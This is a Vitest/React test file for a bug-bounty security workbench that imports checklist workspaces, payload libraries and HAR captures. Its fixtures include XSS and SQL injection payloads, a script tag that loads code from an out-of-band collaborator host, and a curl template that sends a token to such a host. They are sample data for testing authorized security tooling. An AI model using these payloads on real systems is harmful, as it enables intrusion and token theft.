import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { fireEvent, render, screen, waitFor } from '@testing-library/react';
import { db } from '../lib/db';
import { storageManager } from '../core/storage/StorageManager';
import { eventBus } from '../core/bus/EventBus';
import { DEFAULT_PROJECT_ID, projectLocalStorage, setActiveProjectId } from '../core/storage/projectStorage';
import { ToastProvider } from '../lib/toast';
import { parseSecurityArtifact } from '../lib/security/artifactParsers';
import { workbenchBridge } from '../lib/security/workbenchBridge';
import { runnerClient } from '../services/companion/RunnerClient';
import { syncExtensionBridgeOnce } from '../lib/security/useExtensionBridgeSync';
import {
  applyPayloadTransform,
  applyWorkspacePlaceholders,
  bountyDataService,
  extractCategoryChecklists,
  extractTopPayloads,
  findUnresolvedPlaceholders,
} from '../services/bounty/BountyDataService';
import PayloadCrafter from '../components/security/PayloadCrafter';
import ChecklistTracker from '../components/security/ChecklistTracker';
import KnowledgeBase from '../components/security/KnowledgeBase';
import type { VAPTReport } from '../types';

function createSampleWorkspaceBundle() {
  return {
    activeId: 'ws-acme',
    workspaces: [
      {
        id: 'ws-acme',
        name: 'Acme Portal',
        target: 'https://app.acme.example/api/v1/profile',
        host: 'app.acme.example',
        token: 'jwt-test-token-123',
        cookie: 'session=abc987',
        collab: 'probe.oast.pro',
        notes: 'Authorized bug bounty scope *.acme.example',
        methodology: {
          recon: { '0': true, '2': true },
          auth: { '1': true },
        },
        checked: {
          idor: {
            'Test horizontal access by swapping numeric object IDs': true,
            'Ignored unchecked item': false,
          },
        },
        payloadNotes: {
          'xss\u0000<svg onload=alert(1)>': {
            note: 'Reflected cleanly inside search query parameter',
            worked: true,
            workspace: 'Acme Portal',
            updated: 1798000000000,
          },
          'sqli\u00001 OR 1=1': {
            note: 'Blocked by WAF, not vulnerable',
            worked: false,
            workspace: 'Acme Portal',
            updated: 1798000000001,
          },
        },
        report: {
          template: 'idor',
          title: 'IDOR exposes arbitrary account profile details',
          asset: 'https://app.acme.example/api/v1/profile?id=42',
          summary: 'Changing the id parameter leaks other users PII without object ownership checks.',
          impact: 'Full account email and phone exposure across all registered customers.',
          steps: '1. Authenticate as user A\n2. Request /api/v1/profile?id=42',
          poc: 'GET /api/v1/profile?id=42 HTTP/1.1 -> 200 OK',
          remediation: 'Verify req.user.id === targetUserId on the backend.',
          references: 'https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/',
          cvss: { AV: 'N', AC: 'L', PR: 'L', UI: 'N', S: 'U', C: 'H', I: 'N', A: 'N' },
        },
        updated: 1798000000005,
      },
    ],
  };
}

describe('BountyChecklist <-> Nexus AI Unified Integration', () => {
  beforeEach(async () => {
    localStorage.clear();
    sessionStorage.clear();
    eventBus.clear();
    bountyDataService.clearCache();
    setActiveProjectId(DEFAULT_PROJECT_ID);
    await db.init();
    await storageManager.init();
  });

  afterEach(() => {
    vi.restoreAllMocks();
    bountyDataService.clearCache();
    localStorage.clear();
    sessionStorage.clear();
  });

  it('parses BountyChecklist workspace bundles into scope, HTTP seeds, completed checks, verified worked payloads, and CVSS report drafts', () => {
    const raw = JSON.stringify(createSampleWorkspaceBundle());
    const parsed = parseSecurityArtifact(raw, 'bountychecklist-workspace.json');

    expect(parsed.sourceType).toBe('bountychecklist');
    expect(parsed.scopeItems).toHaveLength(1);
    expect(parsed.scopeItems[0].target).toBe('app.acme.example');
    expect(parsed.scopeItems[0].inScope).toBe(true);

    // Worked payload true + non-empty report draft -> 2 findings; worked: false must NOT create a finding
    expect(parsed.findings).toHaveLength(2);
    expect(parsed.findings.some((f) => f.title.includes('xss') && f.verificationStatus === 'verified')).toBe(true);
    expect(parsed.findings.some((f) => f.title.includes('sqli'))).toBe(false);

    const reportFinding = parsed.findings.find((f) => f.title.includes('IDOR'));
    expect(reportFinding?.cvss?.score).toBe(6.5);
    expect(reportFinding?.cvss?.severity).toBe('medium');

    // Methodology (3 checked steps) + Technique checks (1 true item; false ignored)
    expect(parsed.checklists).toHaveLength(4);
    expect(parsed.rawRequests).toHaveLength(1);
    expect(parsed.rawRequests[0]).toContain('Authorization: Bearer jwt-test-token-123');
    expect(parsed.rawRequests[0]).toContain('Cookie: session=abc987');
    expect(parsed.workspaceVars?.collab).toBe('probe.oast.pro');
  });

  it('ingests parsed BountyChecklist bundles canonically into Scope, Report Studio, Checklists, and Workspace Vars', () => {
    const parsed = parseSecurityArtifact(
      JSON.stringify(createSampleWorkspaceBundle()),
      'bountychecklist-workspace.json'
    );

    const summary = workbenchBridge.ingestParsedArtifact(parsed, { switchToHttpTab: false });
    expect(summary.scopeCount).toBe(1);
    expect(summary.findingsCount).toBe(2);
    expect(summary.checklistCount).toBe(4);

    const savedReport = JSON.parse(projectLocalStorage.getItem('nexus_security_report') || '{}') as VAPTReport;
    expect(savedReport.findings).toHaveLength(2);

    const savedChecklists = JSON.parse(projectLocalStorage.getItem('nexus_security_checklists') || '[]');
    expect(savedChecklists).toHaveLength(4);

    const vars = workbenchBridge.getBountyWorkspaceVars();
    expect(vars.host).toBe('app.acme.example');
    expect(vars.collab).toBe('probe.oast.pro');
  });

  it('applies workspace placeholder substitution, domain replacement, transforms, and checklist extraction accurately', () => {
    const resolved = applyWorkspacePlaceholders(
      'curl https://target.com/cb?u={{COLLAB}}&t={{TOKEN}}&next=attacker.com',
      {
        target: 'https://shop.victim.test',
        host: 'shop.victim.test',
        token: 'tok-999',
        collab: 'x123.oast.pro',
      }
    );
    expect(resolved).toBe(
      'curl https://shop.victim.test/cb?u=x123.oast.pro&t=tok-999&next=x123.oast.pro'
    );
    expect(findUnresolvedPlaceholders('hello {{HOST}} and {{COOKIE}}')).toEqual([
      '{{HOST}}',
      '{{COOKIE}}',
    ]);
    expect(applyPayloadTransform('<svg>', 'url')).toBe('%3Csvg%3E');
    expect(applyPayloadTransform('<svg>', 'double-url')).toBe('%253Csvg%253E');
    expect(applyPayloadTransform('<svg>', 'base64')).toBe('PHN2Zz4=');
    expect(applyPayloadTransform('<svg>', 'html')).toBe('&lt;svg&gt;');

    const extracted = extractCategoryChecklists({
      id: 'idor',
      name: 'IDOR',
      icon: '🔑',
      items: [
        {
          id: 'sub1',
          name: 'Sub',
          type: 'content',
          content: [
            { type: 'header', text: 'Direct IDs' },
            { type: 'checklist', text: 'Swap user_id=2' },
            { type: 'technique', title: 'HTTP Method Swap', description: 'Try PUT instead of POST' },
          ],
        },
      ],
    });
    expect(extracted).toHaveLength(2);
    expect(extracted[0].section).toBe('Direct IDs');
    expect(extracted[1].title).toContain('HTTP Method Swap');

    const topOnly = extractTopPayloads(
      {
        file: 'xss.json',
        txt: 'txt/xss.txt',
        name: 'XSS',
        category: 'xss',
        description: 'XSS payloads',
        version: '1.0.0',
        updated: '2026-12-23',
        count: 3,
        size: 100,
        txtSize: 50,
        kind: 'payloads',
        phase: 'client',
        cwe: ['CWE-79'],
        contexts: ['html'],
        top: [2, 0],
      },
      ['a', 'b', 'c']
    );
    expect(topOnly.topPayloads).toEqual(['c', 'a']);
  });

  it('drains queued workspace and HAR pushes from the companion extension bridge cleanly', async () => {
    runnerClient.setConfig({ baseUrl: 'http://127.0.0.1:8787', token: 'bridge-test-secret' });

    const harSample = {
      log: {
        version: '1.2',
        entries: [
          {
            startedDateTime: '2026-12-28T10:00:00.000Z',
            time: 42,
            request: {
              method: 'GET',
              url: 'https://app.acme.example/api/health',
              headers: [{ name: 'Authorization', value: 'Bearer abc' }],
            },
            response: {
              status: 200,
              statusText: 'OK',
              headers: [{ name: 'Content-Type', value: 'application/json' }],
              content: { mimeType: 'application/json', text: '{"ok":true}' },
            },
          },
        ],
      },
    };

    const fetchSpy = vi.spyOn(globalThis, 'fetch').mockResolvedValue(
      new Response(
        JSON.stringify({
          ok: true,
          queued: 0,
          items: [
            {
              id: 'ext-1',
              receivedAt: Date.now(),
              kind: 'workspace',
              source: 'bountychecklist-extension',
              data: createSampleWorkspaceBundle(),
            },
            {
              id: 'ext-2',
              receivedAt: Date.now(),
              kind: 'har',
              source: 'bountychecklist-extension',
              data: harSample,
            },
          ],
        }),
        { status: 200, headers: { 'Content-Type': 'application/json' } }
      )
    );

    const res = await syncExtensionBridgeOnce();
    expect(res.ok).toBe(true);
    expect(res.syncedCount).toBe(2);
    expect(fetchSpy).toHaveBeenCalledWith(
      'http://127.0.0.1:8787/api/extension-bridge?drain=1',
      expect.objectContaining({
        method: 'GET',
        headers: { Authorization: 'Bearer bridge-test-secret' },
      })
    );

    const savedReport = JSON.parse(projectLocalStorage.getItem('nexus_security_report') || '{}') as VAPTReport;
    expect(savedReport.findings.length).toBeGreaterThanOrEqual(2);
  });

  it('renders Bounty Library in PayloadCrafter, substitutes workspace vars, and sends payloads to HTTP Studio & Report Studio', async () => {
    bountyDataService.seedCacheForTest({
      manifest: {
        name: 'BountyChecklist Payloads',
        version: '2.1.0',
        updated: '2026-12-23',
        repository: 'https://github.com/thisisdarkstar/BountyChecklist-Payloads',
        baseUrl: 'https://raw.githubusercontent.com/thisisdarkstar/BountyChecklist-Payloads/master/',
        totalPayloads: 2,
        totalFiles: 1,
        files: [
          {
            file: 'xss.json',
            txt: 'txt/xss.txt',
            name: 'Cross-Site Scripting (XSS)',
            category: 'xss',
            description: 'XSS test probes',
            version: '1.0.0',
            updated: '2026-12-23',
            count: 2,
            size: 120,
            txtSize: 60,
            kind: 'payloads',
            phase: 'client',
            cwe: ['CWE-79'],
            contexts: ['html'],
            top: [0, 1],
          },
        ],
      },
      bundle: {
        version: '2.1.0',
        updated: '2026-12-23',
        totalPayloads: 2,
        payloads: {
          xss: ['<script src="https://{{COLLAB}}/p.js"></script>', 'https://target.com/?q=1'],
        },
      },
    });

    workbenchBridge.setBountyWorkspaceVars({
      target: 'https://portal.demo.test/search',
      host: 'portal.demo.test',
      collab: 'cb.oast.pro',
    });

    const loadHttpEvents: string[] = [];
    const unsub = eventBus.subscribe('workbench:load-http', ({ rawHttp }) => {
      loadHttpEvents.push(rawHttp);
    });

    render(
      <ToastProvider>
        <PayloadCrafter onSendToAI={vi.fn()} />
      </ToastProvider>
    );

    fireEvent.click(screen.getByRole('button', { name: /Bounty Library \(33\.5k\+\)/i }));

    await waitFor(() => {
      expect(screen.getByText(/cb\.oast\.pro\/p\.js/i)).toBeTruthy();
    });

    fireEvent.click(screen.getAllByRole('button', { name: /HTTP Studio/i })[0]);
    expect(loadHttpEvents).toHaveLength(1);
    expect(loadHttpEvents[0]).toContain('Host: portal.demo.test');

    fireEvent.click(screen.getAllByRole('button', { name: /Worked/i })[0]);
    const report = JSON.parse(projectLocalStorage.getItem('nexus_security_report') || '{}') as VAPTReport;
    expect(report.findings.some((f) => f.verificationStatus === 'candidate' && f.cweId === 'CWE-79')).toBe(
      true
    );
    unsub();
  });

  it('loads 7-Phase Methodology in ChecklistTracker and renders External Payload Repos in KnowledgeBase', async () => {
    bountyDataService.seedCacheForTest({
      methodology: {
        version: '1.0.0',
        updated: '2026-12-23',
        title: 'Testing Methodology',
        subtitle: 'Phase-based workflow',
        phases: [
          {
            id: 'recon',
            icon: '🔎',
            name: 'Recon & Surface Mapping',
            goal: 'Map endpoints',
            steps: ['Confirm program scope', 'Enumerate subdomains'],
            categories: ['modern-recon'],
            commands: ['subfinder -d target.com -silent'],
          },
        ],
      },
      externalSources: {
        name: 'External Payload Sources',
        version: '1.1.0',
        lastChecked: '2026-12-23',
        sources: [
          {
            id: 'seclists',
            name: 'SecLists',
            repo: 'danielmiessler/SecLists',
            url: 'https://github.com/danielmiessler/SecLists',
            category: 'wordlists',
            description: 'Curated wordlists and fuzzing lists.',
            tags: ['wordlists', 'fuzzing'],
            stars: 75500,
            links: [
              {
                label: 'common.txt',
                path: 'Discovery/Web-Content/common.txt',
                raw: 'https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt',
              },
            ],
          },
        ],
      },
    });

    render(
      <ToastProvider>
        <ChecklistTracker onSendToAI={vi.fn()} />
        <KnowledgeBase onSendToAI={vi.fn()} />
      </ToastProvider>
    );

    // Switch ChecklistTracker to Bounty 7-Phase Methodology
    fireEvent.click(screen.getByText(/Load Standard Suite/i));
    fireEvent.click(await screen.findByText(/Bounty 7-Phase Methodology/i));
    fireEvent.click(await screen.findByRole('button', { name: /Load 2 Steps/i }));

    await waitFor(() => {
      expect(screen.getByText('Confirm program scope')).toBeTruthy();
      expect(screen.getByText('Enumerate subdomains')).toBeTruthy();
    });

    // Trigger KnowledgeBase External Sources view
    fireEvent.click(screen.getByRole('button', { name: /External Payload Repos \(23\)/i }));
    await waitFor(() => {
      expect(screen.getByText('danielmiessler/SecLists')).toBeTruthy();
    });
    expect(screen.getByRole('button', { name: /Copy cURL/i })).toBeTruthy();
  });
});
